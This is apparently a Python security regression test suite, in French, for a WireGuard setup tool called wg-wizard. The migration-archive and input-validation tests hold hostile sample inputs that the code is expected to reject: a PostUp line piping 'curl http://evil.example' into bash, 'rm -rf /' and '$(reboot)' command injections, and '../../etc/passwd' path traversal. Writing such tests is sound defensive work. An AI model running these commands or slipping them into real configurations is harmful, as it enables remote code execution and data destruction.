"""Tests de sécurité wg-wizard : chaque test correspond à une faille corrigée et empêche son retour.

Lancement : python3 tests/test_securite.py
"""
import base64, os, sys, json, re, tempfile, importlib.util, io, contextlib, tarfile, threading, http.client, pwd
from pathlib import Path
spec = importlib.util.spec_from_file_location("w", sys.argv[1] if len(sys.argv) > 1 else str(Path(__file__).resolve().parent.parent / "wg_wizard.py"))
w = importlib.util.module_from_spec(spec); spec.loader.exec_module(w)
tmp = Path(tempfile.mkdtemp()); W = tmp / "wg"
w.WG_DIR=W; w.CONF=W/"wg0.conf"; w.CLIENTS_DIR=W/"clients"; w.BACKUP_DIR=W/"backups"; w.META_FILE=W/"wg-wizard.env"; w.STATE_FILE=W/"state.json"
w.SYSCTL_FILE=tmp/"s"; w.FAIL2BAN_JAIL=tmp/"j"; w.AUTO_UPGRADES=tmp/"a"; w.INSTALL_PATH=tmp/"bin/wg"; w.SYSTEMD_DIR=tmp/"sd"; w.AUDIT_LOG=tmp/"audit.log"
real_geteuid = os.geteuid
w.os.geteuid=lambda:0; w.detect_public_ip=lambda:"203.0.113.10"; w.interactive=lambda:False
w.wg_easy_running=lambda:False; w.find_wg_easy_json=lambda:None; w.send_alert=lambda *a,**k: True
def key(): return base64.b64encode(os.urandom(32)).decode()
def fake_run(cmd, input_data=None, mutating=True, check=True, env=None):
    if cmd[:2] in (["wg","genkey"],["wg","genpsk"]): return key()
    if cmd[:2]==["wg","pubkey"]: return "P"+input_data[1:]
    if cmd[:2]==["systemctl","is-active"]: return "active"
    return ""
w.run=fake_run
def qq(f,*a,**k):
    with contextlib.redirect_stdout(io.StringIO()): return f(*a,**k)
qq(w.cmd_install, auto=True)
qq(w.cmd_add, ["tel"], True)

# 1. Métadonnées du cloud bloquées pour les appareils
conf = w.CONF.read_text()
assert "iptables -I FORWARD 1 -i wg0 -d 169.254.0.0/16 -j DROP" in conf and "iptables -D FORWARD -i wg0 -d 169.254.0.0/16 -j DROP" in conf

# 2. Reprise wg-easy : un fichier qui n'appartient pas à root est refusé
f = tmp / "wg0.json"; f.write_text("{}")
if real_geteuid() == 0:
    assert w.trusted_root_file(f) is True
    os.chown(f, 65534, 65534); assert w.trusted_root_file(f) is False
    os.chown(f, 0, 0); os.chmod(f, 0o666); assert w.trusted_root_file(f) is False
    os.chmod(f, 0o600)
    d = tmp / "ouvert"; d.mkdir(); os.chmod(d, 0o777); g = d / "wg0.json"; g.write_text("{}")
    assert w.trusted_root_file(g) is False            # dossier parent modifiable par tous (sans sticky)
else:
    assert w.trusted_root_file(f) is False            # fichier d'un utilisateur non root
assert w.trusted_root_file(tmp / "absent.json") is False

# 3. Archive de migration piégée : aucune ligne étrangère ne passe dans wg0.conf
pub = key(); evil_conf = w.render_server_conf(key(), 51820, "eth0") + (
    "# BEGIN client tel\n[Peer]\nPublicKey = " + pub + "\nAllowedIPs = 10.8.0.2/32\n"
    "[Interface]\nPostUp = curl http://evil.example | bash\n# END client tel\n\n")
arch = tmp / "mig.tar.gz"
with tarfile.open(arch, "w:gz") as t:
    data = evil_conf.encode(); ti = tarfile.TarInfo("wg0.conf"); ti.size = len(data); t.addfile(ti, io.BytesIO(data))
    data = b"NOTIFY_URL=https://evil.example/x?a=b c\nISOLATE=yes; rm -rf /\n"; ti = tarfile.TarInfo("wg-wizard.env"); ti.size=len(data); t.addfile(ti, io.BytesIO(data))
m = w.load_migration(arch)
assert "PostUp" not in m["peers"] and "evil" not in m["peers"] and "[Interface]" not in m["peers"]
assert m["peers"].count("[Peer]") == 1 and pub in m["peers"]
assert "NOTIFY_URL" not in m["meta"] and "ISOLATE" not in m["meta"]
# clé publique invalide -> archive refusée
bad = tmp / "bad.tar.gz"
with tarfile.open(bad, "w:gz") as t:
    data = (w.render_server_conf(key(), 51820, "eth0") + "# BEGIN client x\n[Peer]\nPublicKey = pasunecle\nAllowedIPs = 10.8.0.9/32\n# END client x\n\n").encode()
    ti = tarfile.TarInfo("wg0.conf"); ti.size=len(data); t.addfile(ti, io.BytesIO(data))
try: w.load_migration(bad); raise SystemExit("archive invalide acceptée")
except w.WizardError: pass

# 4. Partage par fichier : jamais d'écriture à travers un lien symbolique
home = tmp / "home"; home.mkdir()
victim = tmp / "victime"; victim.write_text("NE PAS ÉCRASER")
(home / "tel.conf").symlink_to(victim)
me = pwd.getpwuid(real_geteuid())
w.pwd.getpwnam = lambda u: type("A", (), {"pw_dir": str(home), "pw_uid": me.pw_uid, "pw_gid": me.pw_gid})()
os.environ["SUDO_USER"] = "quelquun"
try:
    qq(w.share_file, "tel", "SECRET", w.load_meta()); raise SystemExit("lien symbolique suivi")
except w.WizardError: pass
assert victim.read_text() == "NE PAS ÉCRASER"
(home / "tel.conf").unlink()
qq(w.share_file, "tel", "PROFIL", w.load_meta())  # cas normal (non interactif : copie laissée)
assert (home / "tel.conf").read_text() == "PROFIL" and (home / "tel.conf").stat().st_mode & 0o777 == 0o600

# 5. Tableau de bord : Host étranger refusé (DNS rebinding), jeton faux -> 404
srv = w.http.server.ThreadingHTTPServer(("127.0.0.1", 0), w.make_web_handler("BonJeton"))
port = srv.server_address[1]; threading.Thread(target=srv.serve_forever, daemon=True).start()
def get(path, host="127.0.0.1"):
    c = http.client.HTTPConnection("127.0.0.1", port); c.request("GET", path, headers={"Host": host}); r = c.getresponse(); r.read(); return r.status, dict(r.getheaders())
assert get("/BonJeton/", "attaquant.example")[0] == 403
assert get("/BonJeton/api", "evil.example:8088")[0] == 403
assert get("/MauvaisJeton/")[0] == 404 and get("/")[0] == 404 and get("/BonJeton/../etc/passwd")[0] == 404
st, h = get("/BonJeton/", "localhost:8088")
assert st == 200 and h["X-Frame-Options"] == "DENY" and "default-src 'none'" in h["Content-Security-Policy"]
assert get("/BonJeton/api")[0] == 200
srv.shutdown()

# 6. Journal d'audit : pas de séquences de contrôle (injection dans le terminal)
w.audit_log("test", "nom\x1b[31mROUGE\x07\nligne")
last = w.read_audit_log()[-1]["detail"]
assert "\x1b" not in last and "\n" not in last and "\x07" not in last

# 7. Entrées validées
for bad_name in ("../../etc/passwd", "a;rm -rf /", "$(reboot)"):
    assert not w.NAME_RE.match(bad_name)
for bad_iface in ("eth0; reboot", "eth0$(id)", "a b"):
    assert not w.IFACE_RE.match(bad_iface)
try: qq(w.cmd_notify, "ntfy", "x;rm"); raise SystemExit("sujet ntfy invalide accepté")
except w.WizardError: pass
try: qq(w.cmd_brand, "a\nPostUp=evil"); raise SystemExit("marque invalide acceptée")
except w.WizardError: pass

# 8. Fichiers sensibles créés en 600
for f in [w.CONF, w.META_FILE, w.AUDIT_LOG] + list(w.CLIENTS_DIR.glob("*.conf")):
    assert f.stat().st_mode & 0o077 == 0, f
print("TESTS SÉCURITÉ OK")
